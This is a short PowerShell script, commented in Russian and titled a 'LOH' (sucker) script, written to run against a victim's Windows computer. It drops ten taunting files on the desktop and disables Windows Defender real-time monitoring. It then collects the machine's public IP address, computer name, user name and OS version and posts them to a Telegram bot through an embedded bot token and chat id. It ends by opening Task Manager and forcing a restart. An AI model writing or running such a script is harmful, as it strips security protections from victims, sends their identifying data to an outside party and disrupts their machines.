# ЛОХ скрипт — латиница
$bot_token = "7602173582:AAGLX9E5Wa0krQAr2Xs3-fznhYPpbwNNMms"
$chat_id = "-5035885503"

Start-Sleep -Seconds 2

# 1. Создать 10 файлов "LOH" (латиница, чтобы без ошибок)
1..10 | ForEach-Object { New-Item -Path "$env:USERPROFILE\Desktop\LOH$_.txt" -ItemType File -Force }

Start-Sleep -Seconds 2

# 2. Отключить антивирус
Set-MpPreference -DisableRealtimeMonitoring $true

Start-Sleep -Seconds 2

# 3. Отправить IP и данные в Telegram
$ip = (Invoke-WebRequest -Uri "ifconfig.me" -UseBasicParsing).Content.Trim()
$pcName = $env:COMPUTERNAME
$userName = $env:USERNAME
$os = (Get-WmiObject Win32_OperatingSystem).Caption
$data = "IP: $ip`nПК: $pcName`nЮзер: $userName`nОС: $os"

$body = @{ chat_id = $chat_id; text = $data } | ConvertTo-Json
Invoke-RestMethod -Uri "https://api.telegram.org/bot$bot_token/sendMessage" -Method Post -Body $body -ContentType "application/json"

Start-Sleep -Seconds 2

# 4. Открыть диспетчер задач
Start-Process taskmgr

Start-Sleep -Seconds 2

# 5. Перезагрузить ПК
Restart-Computer -Force
